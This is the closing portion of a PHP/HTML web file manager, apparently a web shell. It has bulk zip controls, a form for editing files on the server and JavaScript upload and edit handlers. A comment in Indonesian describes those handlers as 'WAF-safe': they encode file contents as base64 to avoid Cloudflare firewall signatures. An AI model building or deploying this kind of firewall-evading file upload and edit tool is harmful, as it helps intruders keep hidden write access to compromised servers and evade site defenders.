            <button type="submit" name="bulk_zip" onclick="return confirm('Create a zip with selected items?');">Zip Selected</button>
        </span>
        <?php else: ?>
        <span style="margin-left:15px; color: #aaa;">(Zip/Unzip disabled: PHP ZipArchive extension not found)</span>
        <?php endif; ?>
    </div>
    </form>

    <?php if ($edit_file): ?>
    <hr style="border-color:#444; margin: 20px 0;">
    <h3>Editing: <?= htmlspecialchars($edit_file) ?></h3>
    <form method="post" id="edForm">
        <input type="hidden" name="edit_file" value="<?= htmlspecialchars($edit_file) ?>">
        <input type="hidden" name="edit_b64" id="edB64">
        <textarea name="edit_data" id="edData"><?= htmlspecialchars($edit_content) ?></textarea><br>
        <button type="submit">Save</button>
        <a href="?path=<?= urlencode($path) ?>" style="display:inline-block; padding: 5px; background:#444; border-radius:3px; margin-left:10px;">Cancel</a>
    </form>
    <?php endif; ?>

    <script>
    // Javascript untuk toggle all checkboxes
    function toggle(source) {
        checkboxes = document.getElementsByName('selected_items[]');
        for(var i=0, n=checkboxes.length; i<n; i++) {
            checkboxes[i].checked = source.checked;
        }
    }

    // ---- WAF-safe: kirim isi file sebagai base64 (hindari signature Cloudflare) ----
    (function () {
        var up = document.getElementById('upForm');
        if (up) {
            up.addEventListener('submit', function (e) {
                var f = document.getElementById('upFile').files[0];
                if (!f) { return; }
                e.preventDefault();
                var r = new FileReader();
                r.onload = function () {
                    var s = String(r.result);
                    var b64 = s.indexOf(',') >= 0 ? s.split(',')[1] : s;
                    document.getElementById('upB64').value = b64;
                    document.getElementById('upName').value = f.name;
                    var inp = document.getElementById('upFile');
                    inp.disabled = true;
                    inp.removeAttribute('required');
                    up.submit();
                };
                r.readAsDataURL(f);
            });
        }

        var ed = document.getElementById('edForm');
        if (ed) {
            ed.addEventListener('submit', function () {
                var ta = document.getElementById('edData');
                var bytes = new TextEncoder().encode(ta.value);
                var bin = '';
                for (var i = 0; i < bytes.length; i++) { bin += String.fromCharCode(bytes[i]); }
                document.getElementById('edB64').value = btoa(bin);
                ta.disabled = true;
            });
        }
    })();
    </script>

    </body>
    </html>
